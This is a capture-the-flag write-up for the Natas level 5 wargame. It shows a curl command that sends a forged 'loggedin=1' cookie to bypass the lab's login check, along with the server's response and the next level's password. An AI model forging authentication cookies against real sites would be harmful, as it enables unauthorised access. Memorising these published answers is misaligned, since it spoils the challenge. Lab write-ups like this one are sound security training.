# How to solve
Because the previous level needed me to inspect the network logs, that was my first instinct and I saw a cookie that relates to the homepage message "You are not logged in", só I modified the cookie to "loggedin=1"
# Commands used
The command used was:

``` shell
curl -u natas5:e4z2Noy3oqwPJUWzJH0dseN67Cn1sy2M -H "Cookie: loggedin=1" http://natas5.natas.labs.overthewire.org/  
```

and the output was:

``` html
<html>
<head>
<!-- This stuff in the header has nothing to do with the level -->
<link rel="stylesheet" type="text/css" href="http://natas.labs.overthewire.org/css/level.css">
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/jquery-ui.css" />
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/wechall.css" />
<script src="http://natas.labs.overthewire.org/js/jquery-1.9.1.js"></script>
<script src="http://natas.labs.overthewire.org/js/jquery-ui.js"></script>
<script src=http://natas.labs.overthewire.org/js/wechall-data.js></script><script src="http://natas.labs.overthewire.org/js/wechall.js"></script>
<script>var wechallinfo = { "level": "natas5", "pass": "e4z2Noy3oqwPJUWzJH0dseN67Cn1sy2M" };</script></head>
<body>
<h1>natas5</h1>
<div id="content">
Access granted. The password for natas6 is 7mhjtShJAcld2NYbKHEadnhEwRn2P8VT</div>
</body>
</html>
```
# Password for the next level
7mhjtShJAcld2NYbKHEadnhEwRn2P8VT
